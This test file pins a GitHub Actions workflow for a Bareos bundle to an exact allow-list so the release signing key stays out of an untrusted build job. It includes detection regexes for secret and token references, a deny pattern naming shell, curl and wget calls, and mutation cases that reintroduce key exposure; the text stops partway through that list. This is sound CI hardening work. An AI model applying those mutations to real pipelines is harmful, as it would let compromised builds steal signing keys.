/**
 * test/bareosBundleJobSplit.test.js — Bareos 번들 워크플로의 **빌드 / 서명 · 게시 잡 분리**(신뢰 경계 — 선례 secfeed-bundle.yml §9 S-01).
 *
 * 왜: 예전 한 잡(bundle)은 인터넷 스크립트를 root 로 돌리는 컨테이너가 작업 폴더 전체(-v $PWD:/w)를 쓸 수 있었고, 같은 잡의 뒤 단계가 그 폴더의
 *   scripts/bareos-bundle-sign.mjs 를 RELEASE_SIGNING_KEY(포탈 업그레이드도 서명하는 키)와 함께 실행했다 — 빌드가 오염되면 키를 빼낼 수 있었다.
 *
 * 워크플로는 **구조로** 읽는다(이 파일의 엄격한 YAML 부분 해석기 — 새 의존성 없이 · 모르는 표기는 해석 실패 = 시험 실패) 그리고 **허용 목록**으로 고정한다:
 *   최상위 키 · on · permissions {} · concurrency · env(정확히) / 세 잡(build · publish · verify-artifact)의 키 집합 · runs-on · permissions · if · concurrency / 단계 수 · 각 단계의 uses(정확한 판) ·
 *   with · env 키와 값 · run 본문(짧은 것은 글 그대로 · 게시 스크립트는 sha256) — **무엇을 더해도 실패**한다(바꾸려면 EXPECTED 도 함께 · 신뢰 경계를 다시 확인).
 *   표기와 무관한 규칙도 따로 본다: 비밀 · 토큰 참조(`secrets.X` · `secrets['X']` · `toJSON(secrets)` · `github.token` · `github['token']` · `github.*` · `ACTIONS_*`)는
 *   허용된 두 자리(서명 단계 키 · 게시 단계 GH_TOKEN)만 · docker 호출은 build 의 한 줄 · 플래그는 정확한 집합 · run 안 `${{` 없음.
 *
 *  ① 실제 파일은 허용 목록 · 규칙을 모두 지킨다
 *     verify-artifact(PR · main 이 아닌 수동 실행 — publish 조건의 여집합)는 publish 와 **같은 체크아웃 · node · 내려받기 · 점검 명령**이고 비밀 · 쓰기 권한 · 서명 · 게시가 없다.
 *  ② 변이 표(시험 안) — 1차 20개 + 반증 25개(R1 ~ R24 · R16b) + verify-artifact 11개 + 해석기 구멍 9개(반증 2회차 P1 ~ P5 · P9 · CR · 탭 — 모르는 문자 · 모르는 수 꼴): 하나씩 되돌리면 잡는다(해석 실패가 아니라 규칙으로)
 *  ③ 게시 단계 실제 실행(가짜 gh) — 업로드 순서 · 정리(KEEP 3) · 판 형식이 아니면 gh 를 부르기 전에 멈춤
 *  ④ 점검 CLI 실제 실행 — 두 파일만 · 판은 파일 이름에서 · GITHUB_OUTPUT · 스크립트 섞임 · 심링크 · 본체 둘 · 판 불일치 · 미리 만든 포인터 → 실패(출력 없음)
 *  ⑤ 서명 스크립트 — 키를 읽기 전에 받는 쪽 규칙(inspectDist) · 판 불일치 · 내용 규칙 위반 · 포인터 자리 심링크 거부 · 정상 서명은 받는 쪽 검증 통과
 *  ⑥ 빌드 스크립트는 자기 폴더 밖 저장소 파일을 쓰지 않는다(컨테이너에 그 폴더만 붙인다)
 *  ⑦ 로그 주입(반증 4) — 내용 목록 version 원문 · 파일 이름의 줄바꿈 · U+2028 이 점검 CLI · 서명 CLI 출력에서 `::` 로 시작하는 줄을 만들지 못한다
 */
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
const WF = '.github/workflows/bareos-bundle.yml';
const CHECK = path.join(ROOT, 'scripts/bareos-bundle-check.mjs');
const SIGN = path.join(ROOT, 'scripts/bareos-bundle-sign.mjs');
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'bbjobs-'));
after(() => { try { fs.rmSync(TMP, { recursive: true, force: true }); } catch { /* 정리 실패는 시험 결과가 아니다 */ } });

const { signBundle, inspectDist } = await import('../../scripts/bareos-bundle-sign.mjs');
const { keyIdOf, spkiBase64Of, parseKeysDoc, mergeTrust } = await import('../src/upgrade/signatureCore.js');
const BD = await import('../src/bareos/install/bundleDoc.js');
const sha256 = (s) => crypto.createHash('sha256').update(s).digest('hex');

// ── 엄격한 YAML 부분 해석기 ───────────────────────────────────────────────────────────────────────────
// 블록 매핑 · 블록 시퀀스 · 리터럴 블록 스칼라(`|` 만) · 일반/작은따옴표/큰따옴표(JSON 이스케이프만) 스칼라 · `{}` · `[]` 만 읽는다.
// 그 밖(흐름 표기 · 앵커 · 별칭 · 태그 · 접힘 `>` · `|-` · 여러 줄 일반 스칼라 · 중복 키 · 탭 · 같은 들여쓰기의 시퀀스 · 문서 표지)은 **오류** — 시험이 실패하는 쪽으로.
/**
 * 모르는 문자(반증 2회차 P1 ~ P5): ASCII 공백(U+0020)과 줄바꿈(LF) 밖의 공백 · 줄 구분 · 제어 · 서식 문자 — Zs(U+0020 밖) · Zl · Zp · Cc(LF 밖 — CR · 탭 · U+0085 포함) ·
 * Cf(U+FEFF · 폭 없는 문자 · 방향 제어 …) · Cs(홀로 선 서로게이트) · Co(사용자 정의). YAML 해석기마다 이 문자들을 공백 · 줄 구분으로 보는지가 갈려
 * (NBSP 로 시작하는 '#' 줄 = 이 시험엔 주석 · YAML 엔 앞 스칼라의 이어 쓰기 / 주석 안 U+2028 · U+0085 = 줄 구분일 수 있음) 시험과 GitHub 가 다르게 읽는다 — 전부 거부한다.
 * 한글 · 기호(— · ›)는 그대로 허용한다. 걸리면 '모르는 문자 U+XXXX(n줄)' 한 줄, 없으면 ''.
 */
function unknownCharIssue(text) {
  const m = /(?![ \n])[\p{Zs}\p{Zl}\p{Zp}\p{Cc}\p{Cf}\p{Cs}\p{Co}]/u.exec(String(text));
  if (!m) return '';
  const line = String(text).slice(0, m.index).split('\n').length;
  return `모르는 문자 U+${m[0].codePointAt(0).toString(16).toUpperCase().padStart(4, '0')}(${line}줄) — ASCII 공백 · 줄바꿈(LF) 밖의 공백 · 줄 구분 · 제어 · 서식 문자는 허용하지 않는다`;
}

function parseWorkflowYaml(text) {
  const uc = unknownCharIssue(text);
  if (uc) throw new Error(`YAML ${uc}`);
  const L = text.split('\n');
  let i = 0;
  const fail = (m) => { throw new Error(`YAML ${i + 1}줄: ${m}`); };
  const indentOf = (l) => { if (/^ *\t/.test(l)) fail('탭 들여쓰기'); return /^ */.exec(l)[0].length; };
  const skippable = (l) => /^ *$/.test(l) || /^ *#/.test(l);
  const skip = () => { while (i < L.length && skippable(L[i])) i++; };
  const KEY_RE = /^([A-Za-z_][A-Za-z0-9_-]*):(?: (.*))?$/;
  function scalar(raw) {
    let s = raw.replace(/^ +| +$/g, '');
    if (s === '' || s.startsWith('#')) return undefined;
    if (s === '{}') return {};
    if (s === '[]') return [];
    if (/^[{[&*!%@`|>?:,]/.test(s) || /^- /.test(s) || s === '-' || s === '---') fail(`지원하지 않는 표기: ${s.slice(0, 30)}`);
    if (s.startsWith("'")) { const m = /^'((?:[^']|'')*)'(?: +#.*)?$/.exec(s); if (!m) fail('작은따옴표 스칼라'); return m[1].replace(/''/g, "'"); }
    if (s.startsWith('"')) {
      const m = /^"((?:[^"\\]|\\.)*)"(?: +#.*)?$/.exec(s); if (!m) fail('큰따옴표 스칼라');
      try { return JSON.parse(`"${m[1]}"`); } catch { return fail('큰따옴표 이스케이프(JSON 것만)'); }
    }
    const c = s.search(/ #/); if (c >= 0) s = s.slice(0, c).replace(/ +$/, '');
    if (/: |:$/.test(s)) fail(`일반 스칼라에 ': '(${s.slice(0, 30)})`);
    if (s === 'true' || s === 'false') return s === 'true';
    if (s === 'null' || s === '~') return null;
    if (/^(?:0|[1-9][0-9]*)$/.test(s)) return Number(s);
    if (/^[-+.]?[0-9]/.test(s) || /^[-+]?\.(?:inf|nan)$/i.test(s)) fail(`모르는 수 꼴: ${s.slice(0, 30)}(0 하나 또는 앞자리 0 없는 10진 정수만)`);
    if (/^(?:yes|no|on|off|y|n|True|False|TRUE|FALSE|Yes|No|ON|OFF|Null|NULL)$/.test(s)) fail(`모호한 스칼라: ${s}`);
    return s;
  }
  function block(keyIndent) {
    const out = []; let ci = -1;
    while (i < L.length) {
      const l = L[i];
      if (/^ *$/.test(l)) { out.push(''); i++; continue; }
      const ind = indentOf(l);
      if (ind <= keyIndent) break;
      if (ci < 0) ci = ind; else if (ind < ci) fail('블록 스칼라 들여쓰기');
      out.push(l.slice(ci)); i++;
    }
    while (out.length && out[out.length - 1] === '') out.pop();
    if (!out.length) fail('빈 블록 스칼라');
    return `${out.join('\n')}\n`;
  }
  function value(rest, keyIndent) {
    const r = (rest ?? '').replace(/^ +| +$/g, '');
    if (r === '|') return block(keyIndent);
    const v = scalar(r);
    if (v !== undefined) return v;
    skip();
    if (i >= L.length) return null;
    const nind = indentOf(L[i]);
    if (nind <= keyIndent) return null;
    const body = L[i].slice(nind);
    return body.startsWith('- ') || body === '-' ? seq(nind) : map(nind);
  }
  function map(indent) {
    const obj = {};
    for (;;) {
      skip(); if (i >= L.length) break;
      const ind = indentOf(L[i]);
      if (ind < indent) break;
      if (ind > indent) fail('들여쓰기가 맞지 않습니다');
      const m = KEY_RE.exec(L[i].slice(ind));
      if (!m) fail(`매핑 줄이 아닙니다: ${L[i].trim().slice(0, 40)}`);
      if (Object.hasOwn(obj, m[1])) fail(`중복 키: ${m[1]}`);
      i++;
      obj[m[1]] = value(m[2], ind);
    }
    return obj;
  }
  function seq(indent) {
    const arr = [];
    for (;;) {
      skip(); if (i >= L.length) break;
      const ind = indentOf(L[i]);
      if (ind < indent) break;
      if (ind > indent) fail('시퀀스 들여쓰기');
      const body = L[i].slice(ind);
      if (!body.startsWith('- ')) fail('시퀀스 항목이 아닙니다');
      const item = body.slice(2);
      if (KEY_RE.test(item.replace(/ +$/, ''))) { L[i] = `${' '.repeat(ind + 2)}${item}`; arr.push(map(ind + 2)); continue; }
      const v = scalar(item); if (v === undefined || (typeof v === 'object' && v !== null)) fail('시퀀스 스칼라');
      i++; arr.push(v);
    }
    return arr;
  }
  const doc = map(0);
  skip();
  if (i < L.length) fail('남은 줄');
  return doc;
}

// ── 허용 목록 ─────────────────────────────────────────────────────────────────────────────────────────
const RUN = {
  buildContainer: [
    'mkdir -p dist-bareos',
    'docker run --rm -e RUN_NO="$GITHUB_RUN_NUMBER" \\',
    '  -v "$PWD/packaging/bareos-bundle:/src:ro" -v "$PWD/dist-bareos:/out" rockylinux:9 \\',
    '  bash /src/build-bundle.sh /out',
    'sudo chown -R "$(id -u):$(id -g)" dist-bareos',
    'ls -l dist-bareos',
  ].join('\n') + '\n',
  check: 'node scripts/bareos-bundle-check.mjs --dist dist-bareos',
  sign: 'node scripts/bareos-bundle-sign.mjs --version "$BUNDLE_VERSION" --dist dist-bareos',
};
/** 게시 단계 run 본문(주석 포함 글 그대로)의 sha256 — 바꾸려면 ③(실제 실행)이 통과하는지 보고 여기도 갱신. */
const PUBLISH_RUN_SHA256 = '8de66a2cfb214fe9861ed002f0dddafc94ba9fcb61549a8318fcf445fbda15c3';
const DOCKER_TOKENS = ['docker', 'run', '--rm', '-e', 'RUN_NO="$GITHUB_RUN_NUMBER"', '-v', '"$PWD/packaging/bareos-bundle:/src:ro"', '-v', '"$PWD/dist-bareos:/out"',
  'rockylinux:9', 'bash', '/src/build-bundle.sh', '/out'];
const CHECKOUT = { uses: 'actions/checkout@v4', with: { 'persist-credentials': false } };
const SETUP_NODE = { uses: 'actions/setup-node@v4', with: { 'node-version': '${{ env.NODE_VERSION }}' } };
const DOWNLOAD = { uses: 'actions/download-artifact@v4', with: { name: 'bareos-bundle-data', path: 'dist-bareos' } };
const PUBLISH_IF = "github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main'";
/** verify-artifact 는 publish 가 돌지 않는 실행에서만 — PUBLISH_IF 의 여집합(드모르간). 시험 ① 이 사건 · 브랜치 표로 여집합을 확인한다. */
const VERIFY_IF = "github.event_name != 'workflow_dispatch' || github.ref != 'refs/heads/main'";
const EXPECTED = {
  name: 'bareos-bundle',
  on: { workflow_dispatch: null, pull_request: { paths: ['packaging/bareos-bundle/**', 'scripts/bareos-bundle-sign.mjs', 'scripts/bareos-bundle-check.mjs',
    'server/src/bareos/install/bundleDoc.js', '.github/workflows/bareos-bundle.yml'] } },
  permissions: {},
  concurrency: { group: 'bareos-bundle-${{ github.event_name }}', 'cancel-in-progress': false },
  env: { NODE_VERSION: '22.23.5', BUNDLE_TAG: 'bareos-bundle', KEEP: '3' },
  jobs: {
    build: {
      'runs-on': 'ubuntu-latest', 'timeout-minutes': 60, permissions: { contents: 'read' },
      steps: [
        CHECKOUT, SETUP_NODE,
        { run: RUN.buildContainer },
        { run: RUN.check },
        { uses: 'actions/upload-artifact@v4', with: { name: 'bareos-bundle-data', path: 'dist-bareos/bareos-bundle-*.tar.gz\ndist-bareos/bareos-bundle-*.json\n',
          'retention-days': 1, 'compression-level': 0, 'if-no-files-found': 'error' } },
      ],
    },
    publish: {
      needs: 'build', if: PUBLISH_IF, 'runs-on': 'ubuntu-latest', 'timeout-minutes': 30,
      permissions: { contents: 'write' }, concurrency: { group: 'bareos-bundle-publish', 'cancel-in-progress': false },
      steps: [
        CHECKOUT, SETUP_NODE,
        DOWNLOAD,
        { id: 'check', run: RUN.check },
        { env: { RELEASE_SIGNING_KEY: '${{ secrets.RELEASE_SIGNING_KEY }}', BUNDLE_VERSION: '${{ steps.check.outputs.version }}' }, run: RUN.sign },
        { env: { GH_TOKEN: '${{ github.token }}', GH_REPO: '${{ github.repository }}', BUNDLE_VERSION: '${{ steps.check.outputs.version }}' }, run: { sha256: PUBLISH_RUN_SHA256 } },
      ],
    },
    'verify-artifact': {
      needs: 'build', if: VERIFY_IF, 'runs-on': 'ubuntu-latest', 'timeout-minutes': 15, permissions: { contents: 'read' },
      steps: [CHECKOUT, SETUP_NODE, DOWNLOAD, { run: RUN.check }],
    },
  },
};
/** 비밀 · 토큰에 닿는 참조가 허용된 자리(경로 → 정확한 값). 그 밖 어디에도(키 · 값 · 이름 · run · if) 없어야 한다. */
const SENSITIVE_OK = new Map([
  ['jobs.publish.steps[4].env.RELEASE_SIGNING_KEY', '${{ secrets.RELEASE_SIGNING_KEY }}'],
  ['jobs.publish.steps[5].env.GH_TOKEN', '${{ github.token }}'],
]);
// 표기와 무관하게: secrets 문맥 전체 · github 문맥의 허용 속성(event_name · ref · repository) 밖(token · [..] · * · 문맥 통째) · toJSON · ACTIONS_* 변수
const SENSITIVE_RE = /\bsecrets\b|(?<![./\w-])github\b(?!\s*\.\s*(?:event_name|ref|repository)\b)|\btoJSON\s*\(|\bACTIONS_[A-Z_]+|\bGITHUB_TOKEN\b/;
const FIX_HINT = '— 이 워크플로는 허용 목록으로 고정돼 있다: 바꾸려면 server/test/bareosBundleJobSplit.test.js 의 EXPECTED(· PUBLISH_RUN_SHA256)도 함께 고치고 잡 분리 신뢰 경계(키 · 쓰기 권한 · 새 체크아웃 · 내려받은 폴더 실행 금지)를 다시 확인할 것';

const isObj = (x) => x && typeof x === 'object' && !Array.isArray(x);
const short = (x) => JSON.stringify(x)?.slice(0, 120);
function diffAllow(exp, act, at, out) {
  if (isObj(exp) && Object.keys(exp).length === 1 && typeof exp.sha256 === 'string') {
    if (typeof act !== 'string' || sha256(act) !== exp.sha256) out.push(`${at}: run 본문이 허용 목록(sha256)과 다르다(지금 ${typeof act === 'string' ? sha256(act) : short(act)})`);
    return;
  }
  if (isObj(exp)) {
    if (!isObj(act)) { out.push(`${at}: 매핑이어야 한다(지금 ${short(act)})`); return; }
    const ek = Object.keys(exp); const ak = Object.keys(act);
    const add = ak.filter((k) => !ek.includes(k)); const miss = ek.filter((k) => !ak.includes(k));
    if (add.length) out.push(`${at}: 허용 목록에 없는 키 ${add.join(', ')}`);
    if (miss.length) out.push(`${at}: 빠진 키 ${miss.join(', ')}`);
    for (const k of ek) if (ak.includes(k)) diffAllow(exp[k], act[k], `${at}.${k}`, out);
    return;
  }
  if (Array.isArray(exp)) {
    if (!Array.isArray(act)) { out.push(`${at}: 목록이어야 한다(지금 ${short(act)})`); return; }
    if (act.length !== exp.length) out.push(`${at}: 항목 수 ${act.length}(허용 목록 ${exp.length})`);
    for (let k = 0; k < Math.min(exp.length, act.length); k++) diffAllow(exp[k], act[k], `${at}[${k}]`, out);
    return;
  }
  if (act !== exp) out.push(`${at}: 값 ${short(act)} ≠ 허용 ${short(exp)}`);
}
/** 모든 키 · 값을 (경로, 글) 로 훑는다. */
function walk(node, at, fn) {
  if (Array.isArray(node)) node.forEach((v, k) => walk(v, `${at}[${k}]`, fn));
  else if (isObj(node)) for (const [k, v] of Object.entries(node)) { fn(`${at ? `${at}.` : ''}${k}`, k, 'key'); walk(v, `${at ? `${at}.` : ''}${k}`, fn); }
  else if (typeof node === 'string') fn(at, node, 'value');
}
const stepsOfJob = (doc, job) => (Array.isArray(doc?.jobs?.[job]?.steps) ? doc.jobs[job].steps : []);
const JOBS = ['build', 'publish', 'verify-artifact'];
const runsOf = (doc) => JOBS.flatMap((j) => stepsOfJob(doc, j).map((s, k) => ({ at: `jobs.${j}.steps[${k}]`, job: j, run: isObj(s) && typeof s.run === 'string' ? s.run : null })))
  .filter((r) => r.run !== null);

/**
 * `github.event_name (==|!=) '<값>' (&&|||) github.ref (==|!=) '<값>'` 꼴만 해석한다(코드로 실행하지 않는다). 다른 꼴이면 null.
 */
function evalIf(expr, ev, ref) {
  const m = /^github\.event_name (==|!=) '([a-z_]+)' (&&|\|\|) github\.ref (==|!=) '([^']+)'$/.exec(String(expr ?? ''));
  if (!m) return null;
  const a = m[1] === '==' ? ev === m[2] : ev !== m[2];
  const b = m[4] === '==' ? ref === m[5] : ref !== m[5];
  return m[3] === '&&' ? a && b : a || b;
}

/**
 * 잡 분리 규칙 위반 목록(비면 통과). 시험 ② 가 이 함수에 변이를 넣어 잡는지 본다.
 * @param {string} text 워크플로 원문
 */
function workflowProblems(text) {
  const uc = unknownCharIssue(text);
  if (uc) return [uc];
  let doc;
  try { doc = parseWorkflowYaml(text); } catch (e) { return [`YAML 을 이 시험의 엄격한 해석기로 읽지 못했다(모르는 표기는 허용하지 않는다): ${e.message}`]; }
  const P = [];
  // 1) 비밀 · 토큰 참조 — 표기와 무관 · 허용된 두 자리만(값까지 정확히)
  walk(doc, '', (at, s, kind) => {
    if (!SENSITIVE_RE.test(s)) return;
    if (kind === 'value' && SENSITIVE_OK.get(at) === s) return;
    P.push(`비밀 · 토큰 참조가 허용된 자리 밖에 있다: ${at}${kind === 'key' ? '(키)' : ''} = ${short(s)}`);
  });
  for (const [at, s] of SENSITIVE_OK) {
    const v = at.split(/\.|\[|\]\.?/).filter(Boolean).reduce((o, k) => (o == null ? o : o[/^\d+$/.test(k) ? Number(k) : k]), doc);
    if (v !== s) P.push(`허용된 비밀 · 토큰 자리가 비었거나 달라졌다: ${at}`);
  }
  // 2) run 블록 — `${{ }}` 없음 · docker 는 build 컨테이너 단계 한 줄 · 플래그는 정확한 집합
  const runs = runsOf(doc);
  for (const r of runs) if (r.run.includes('${{')) P.push(`run 안에 \${{ }} 가 있다: ${r.at}`);
  const dockerRuns = runs.filter((r) => /\bdocker\b/.test(r.run));
  if (dockerRuns.length !== 1 || dockerRuns[0].at !== 'jobs.build.steps[2]') P.push(`docker 호출은 build 잡 컨테이너 단계 한 곳이어야 한다(지금 ${dockerRuns.map((r) => r.at).join(', ') || '없음'})`);
  for (const r of dockerRuns) {
    const joined = r.run.replace(/\\\n/g, ' ');
    const lines = joined.split('\n').filter((l) => /\bdocker\b/.test(l));
    if (lines.length !== 1) { P.push(`docker 를 부르는 줄이 하나가 아니다: ${r.at}`); continue; }
    const tok = lines[0].trim().split(/\s+/);
    const add = tok.filter((t) => !DOCKER_TOKENS.includes(t)); const miss = DOCKER_TOKENS.filter((t) => !tok.includes(t));
    if (add.length || miss.length || tok.join(' ') !== DOCKER_TOKENS.join(' ')) P.push(`docker run 플래그가 허용 목록과 다르다: 더함 ${add.join(' ') || '(없음)'} · 빠짐 ${miss.join(' ') || '(없음)'}`);
  }
  // 3) publish 의 run — 고정 스크립트 말고 아무것도 실행하지 않는다(허용 목록과 별개로 사유를 분명히)
  for (const r of runs.filter((x) => x.job !== 'build')) {
    if (/\bnode\s+(?!scripts\/bareos-bundle-(check|sign)\.mjs\b)/.test(r.run)) P.push(`publish 가 고정 스크립트 말고 node 를 부른다: ${r.at}`);
    if (/(^|[\s;&|(`])(bash|sh|source|python3?|perl|chmod|eval|exec|tar|unzip|cp|mv|ln|install|curl|wget)\s/m.test(r.run)) P.push(`publish 가 셸 · 해석기 · 복사 · 받기를 부른다: ${r.at}`);
    if (/(^|[\s;&|(`])\.{1,2}\//m.test(r.run) || /(^|[\s;&|(`])\.\s+\S/m.test(r.run)) P.push(`publish 가 상대 경로 실행 · source 를 한다: ${r.at}`);
    if (/dist-bareos\/[^\s"']*\.(sh|mjs|cjs|js|py)\b/.test(r.run)) P.push(`publish 가 내려받은 폴더의 코드를 가리킨다: ${r.at}`);
  }
  // 4) 게시 스크립트 — 판은 env · gh 전에 형식 검사 · 업로드 순서 · 재시도 · 정리(sha256 이 바뀌었을 때 무엇이 깨졌는지 알려 주려고)
  const pubRun = stepsOfJob(doc, 'publish')[5]?.run;
  if (typeof pubRun === 'string') {
    const iV = pubRun.indexOf('v="$BUNDLE_VERSION"'); const iRe = pubRun.indexOf('[[ "$v" =~ ^[0-9]{1,9}\\.[0-9]{1,9}\\.[0-9]{1,9}$ ]] || {'); const iGh = pubRun.indexOf('gh release');
    if (!(iV >= 0 && iRe > iV && iGh > iRe)) P.push('게시 단계가 gh 를 부르기 전에 판 형식을 보지 않는다');
    const loop = pubRun.indexOf('for f in "dist-bareos/bareos-bundle-$v.tar.gz" "dist-bareos/bareos-bundle-$v.json" "dist-bareos/bareos-bundle-$v.manifest.json"; do');
    const ptr = pubRun.indexOf('gh release upload "$BUNDLE_TAG" dist-bareos/bareos-bundle.json --clobber');
    const done = pubRun.indexOf('\ndone', loop);
    if (!(loop >= 0 && done > loop && ptr > done)) P.push('업로드 순서(본체 → 내용 → manifest → 포인터 마지막)가 아니다');
    if (!pubRun.includes('ok=0; for i in 1 2 3; do if gh release upload "$BUNDLE_TAG" "$f" --clobber; then ok=1; break; fi; sleep $((i*5)); done')) P.push('업로드 재시도가 바뀌었다');
    if (!pubRun.includes("| tail -n +$((KEEP+1)) > old.txt") || !pubRun.includes('gh release delete-asset "$BUNDLE_TAG" "$n" -y')) P.push('옛 판 정리가 바뀌었다');
  }
  // 4-b) verify-artifact 와 publish — 같은 체크아웃 · node · 내려받기 · 점검 명령(publish 앞 네 단계에서 id 만 뺀 것과 같다) · 조건은 서로 여집합
  const pubSteps = stepsOfJob(doc, 'publish'); const verSteps = stepsOfJob(doc, 'verify-artifact');
  const noNameId = (x) => { if (!isObj(x)) return x; const { name: _n, id: _i, ...rest } = x; return rest; };
  if (verSteps.length !== 4 || JSON.stringify(verSteps.map(noNameId)) !== JSON.stringify(pubSteps.slice(0, 4).map(noNameId))) {
    P.push('verify-artifact 의 단계가 publish 의 체크아웃 · node · 내려받기 · 점검(같은 명령)과 같지 않다');
  }
  const cond = (j) => doc?.jobs?.[j]?.if;
  for (const ev of ['pull_request', 'workflow_dispatch', 'push']) {
    for (const ref of ['refs/heads/main', 'refs/heads/feature', 'refs/pull/1/merge']) {
      const p = evalIf(cond('publish'), ev, ref); const v = evalIf(cond('verify-artifact'), ev, ref);
      if (p === null || v === null) { P.push('publish · verify-artifact 조건을 읽지 못했다(허용한 꼴이 아니다)'); break; }
      if (p === v) P.push(`publish · verify-artifact 조건이 여집합이 아니다(${ev} · ${ref}: 둘 다 ${p ? '돎' : '안 돎'})`);
    }
  }
  // 5) 허용 목록 — 단계 이름은 자유(문자열이면) · 그 밖은 정확히
  const strip = (d) => {
    const c = structuredClone(d);
    for (const j of JOBS) {
      for (const s of stepsOfJob(c, j)) {
        if (!isObj(s)) continue;
        if (typeof s.name !== 'string') P.push(`jobs.${j} 단계에 이름(문자열)이 없다`);
        delete s.name;
      }
    }
    return c;
  };
  const diffs = [];
  diffAllow(EXPECTED, strip(doc), 'workflow', diffs);
  for (const d of diffs) P.push(`${d} ${FIX_HINT}`);
  return P;
}

test('① 워크플로 구조 — 실제 파일은 허용 목록 · 규칙을 모두 지킨다', () => {
  const text = fs.readFileSync(path.join(ROOT, WF), 'utf8');
  assert.deepEqual(workflowProblems(text), []);
  // 주석의 사용자 할 일 · 결정이 남아 있다(Environment 를 넣지 않은 이유 — 지우면 다음 사람이 environment: 만 넣고 끝낸다)
  assert.match(text, /# Environment\(배포 브랜치 규칙\)를 아직 쓰지 않는 이유/);
  assert.match(text, /# 잡을 나눈다\(신뢰 경계/);
  assert.match(text, /#\s+이 파일은 server\/test\/bareosBundleJobSplit\.test\.js 가 \*\*허용 목록\*\*/);
  assert.equal(unknownCharIssue(text), '', '워크플로 파일에 모르는 문자(공백 · 줄 구분 · 제어 · 서식)가 없다');
  // 해석기 자체 — 지원하지 않는 표기는 실패(모르는 것을 조용히 다르게 읽지 않는다)
  const ch = (n) => String.fromCodePoint(n);
  for (const n of [0xa0, 0xfeff, 0x2028, 0x2029, 0x85, 0x0d, 0x09, 0x200b, 0x202e, 0x3000, 0x2007, 0x1680, 0xe000, 0xd800]) {
    const bad = `a: 1\n${ch(n)}# x\nb: 2\n`;
    assert.throws(() => parseWorkflowYaml(bad), /모르는 문자/, `U+${n.toString(16)}`);
    assert.match(unknownCharIssue(bad), /^모르는 문자 U\+/);
  }
  assert.equal(unknownCharIssue('# 한글 주석 — 기호 › · ①\na: 1\n'), '', '한글 · 기호는 허용');
  for (const num of ['030', '00', '0o7', '0x1F', '+1', '-1', '.5', '1.0', '1e3', '1_000', '.inf', '-.NaN']) {
    assert.throws(() => parseWorkflowYaml(`a: ${num}\n`), /모르는 수 꼴/, num);
  }
  assert.deepEqual(parseWorkflowYaml('a: 0\nb: 30\n'), { a: 0, b: 30 });
  for (const bad of ['a: {b: 1}\n', 'a: &x 1\n', 'a: *x\n', 'a: >\n  x\n', 'a: |-\n  x\n', 'a: 1\na: 2\n', 'a:\n\t- x\n', 'a: b: c\n', 'a: on\n', 'a: plain\n  more\n', '---\na: 1\n', 'a:\n- x\n']) {
    assert.throws(() => parseWorkflowYaml(bad), /YAML/, JSON.stringify(bad));
  }
  assert.deepEqual(parseWorkflowYaml("a:\n  b: |\n    x\n    # y\n\n    z\n  c: 'q''s' # t\n  d:\n    - \"\\u0041\"\n    - k: 1\n      l: true\n"),
    { a: { b: 'x\n# y\n\nz\n', c: "q's", d: ['A', { k: 1, l: true }] } });
});

test('② 변이 표 — 규칙을 하나씩 되돌리면 잡는다(해석 실패가 아니라 규칙으로)', (t) => {
  const base = fs.readFileSync(path.join(ROOT, WF), 'utf8');
  const sub = (a, b) => (s) => { assert.ok(s.includes(a), `변이 기준 글이 없습니다: ${a.slice(0, 60)}`); return s.replace(a, b); };
  const CHECK_BUILD = '      - name: Show bundle contents (receiver checks — publish checks again)\n        run: node scripts/bareos-bundle-check.mjs --dist dist-bareos\n\n';
  const CHECK_PUB = '      - name: Check bundle (receiver rules — version from the files, not from the build job)\n        id: check\n        run: node scripts/bareos-bundle-check.mjs --dist dist-bareos\n\n';
  const ch = (n) => String.fromCodePoint(n);
  const SIGN_RUN = '        run: node scripts/bareos-bundle-sign.mjs --version "$BUNDLE_VERSION" --dist dist-bareos';
  const VER_CHECK = '      - name: Check bundle (same receiver check as publish — no signing, no publishing)\n        run: node scripts/bareos-bundle-check.mjs --dist dist-bareos';
  const VER_DL = '      - name: Download bundle data (same artifact and path as publish)\n        uses: actions/download-artifact@v4\n        with:\n          name: bareos-bundle-data\n          path: dist-bareos\n';
  const PUB_CHECKOUT = '      - name: Checkout (fresh — build 잡의 작업 폴더를 쓰지 않는다)\n        uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n\n';
  const MUT = [
    // 처음 20개(1차 패치)
    ['build 잡에 키를 되돌림', sub(`${CHECK_BUILD}      - name: Upload`, CHECK_BUILD.replace('        run:', '        env:\n          RELEASE_SIGNING_KEY: ${{ secrets.RELEASE_SIGNING_KEY }}\n        run:') + '      - name: Upload')],
    ['build 잡 contents: write', sub('    permissions:\n      contents: read\n', '    permissions:\n      contents: write\n')],
    ['최상위 contents: write', sub('\npermissions: {}\n', '\npermissions:\n  contents: write\n')],
    ['publish 의 새 체크아웃을 뺌', sub(PUB_CHECKOUT, '')],
    ['산출물에 서명 스크립트 포함', sub('            dist-bareos/bareos-bundle-*.json\n', '            dist-bareos/bareos-bundle-*.json\n            scripts/bareos-bundle-sign.mjs\n')],
    ['publish 가 내려받은 서명 스크립트 실행', sub('run: node scripts/bareos-bundle-sign.mjs --version', 'run: node dist-bareos/bareos-bundle-sign.mjs --version')],
    ['서명 판을 build 잡 출력으로(run 안 ${{ }})', sub('run: node scripts/bareos-bundle-sign.mjs --version "$BUNDLE_VERSION"', 'run: node scripts/bareos-bundle-sign.mjs --version "${{ needs.build.outputs.version }}"')],
    ['컨테이너에 작업 폴더 전체(-v)', sub('-v "$PWD/packaging/bareos-bundle:/src:ro" -v "$PWD/dist-bareos:/out" rockylinux:9', '-v "$PWD:/w" -w /w rockylinux:9')],
    ['publish 조건 제거', sub("    if: github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main'\n", '')],
    ['publish 동시성 취소', sub('      group: bareos-bundle-publish\n      cancel-in-progress: false', '      group: bareos-bundle-publish\n      cancel-in-progress: true')],
    ['publish 에 npm ci', sub('      - name: Download bundle data\n', '      - name: Install\n        run: npm ci\n\n      - name: Download bundle data\n')],
    ['포인터를 본체보다 먼저', sub('          # 본체 → 내용 목록 → manifest 를 먼저', '          gh release upload "$BUNDLE_TAG" dist-bareos/bareos-bundle.json --clobber\n          # 본체 → 내용 목록 → manifest 를 먼저')],
